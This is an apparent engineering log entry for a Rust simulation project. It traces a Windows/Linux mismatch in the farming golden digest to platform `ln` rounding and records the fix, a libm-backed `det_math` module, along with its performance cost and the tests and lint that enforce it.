- **Cause**: Rust's `f64::exp`, `ln`, `powf`, `sin`, `cos`, `atan2` and the other transcendental methods call the operating system's maths library (Microsoft's C runtime on Windows, glibc on Linux), and those round the last bit differently for some inputs. Proved on Windows, not argued: the golden run makes 379,068 such calls (299,204 exp, 79,596 ln, 268 f32 sin; 36,708 different inputs); against the correctly rounded answers (Python's decimal at 60 digits) Microsoft's `ln` is one bit off on 64 of its 28,011 inputs and `exp` on 30 of 8,695; replaying the run with every `ln` answered correctly rounded, as glibc answers, gives the Linux digest `27d6b950...` exactly, and with only `exp` replaced the digest stays the Windows one. So the culprit was `f64::ln` (the pests' growth and the humidity's time to target take logarithms every tick). Not a farm bug and not a per-platform golden: a home simulated on a Linux host and on the player's Windows desktop (docs/design/companion-play.md, rungs 3a to 5) and an MMO server and its clients must compute the same bits.
- **Fix**: `humanity_core::det_math` (`crates/humanity-core/src/det_math.rs`): the transcendental functions for f32 and f64, named as the std methods, backed by the pure-Rust `libm` crate (MIT, rust-lang's own, already in the build under rapier, so nothing was downloaded; its only per-architecture parts are sqrt, fma and rint, which IEEE 754 makes exact). Every call in the core, ship, terrain and systems crates' non-test code and in the engine's simulation files (472 + 9 sites) goes through it (`crate::det_math` in the three upper crates, a re-export); glam's own rotations go through libm by glam's `libm` feature and rapier through `enhanced-determinism` (the workspace Cargo.toml), and libm is optimised in dev builds. The farming golden was re-recorded once on Windows with the new maths (`b7e5f068...`; the platform maths, not a gameplay change). `farming::step_tests`' with-air bound on a dying crop's health seconds went from one step to a step and a tenth: the same camelina's death, a crossing near the humidity cap that a step-late cap shifts within a step, moved from 557 s to 624 s at a 600 s tick by the last bits alone (it passed under one step on glibc). libm is not correctly rounded either (it differs from the correctly rounded answer more often than Microsoft's does, still within one bit), but it is the same code, so the same bits, everywhere. Cost: the golden run's own 379,068 maths calls replayed in order take 3.6 ms on the platform's library and 5.8 ms on libm, about 11 microseconds more per farm tick against a tick of about 1.4 ms (under 1%, below the 5% budget rule); the whole farm timed both ways in one release binary, alternately, could not tell them apart (best of 7, 200 ticks: 574 ms std, 542 ms libm, on a machine busy with other builds). libm's f32 powf is 5x the platform's, so the planet albedo bake's two per-texel colour lines (25 million calls a bake, drawn only) keep std with a `det-math-exempt` reason.
- **Held by**: `humanity_core::det_math::tests` (every function's bits on a spread of inputs, taken from libm on Windows at inputs where Microsoft's answer differs, so the table goes red if det_math is ever backed by the platform again: seen red so, 157 of its 267 pins), `tests/det_math_lint.rs` in `just lints` (no std transcendental in those crates' non-test code; seen red on main at 646fba00a with 481 calls), and the farming golden itself. The cross-platform proof is the next build-desktop run: its Linux x64 and arm64 relay jobs run the same golden and the same pins.
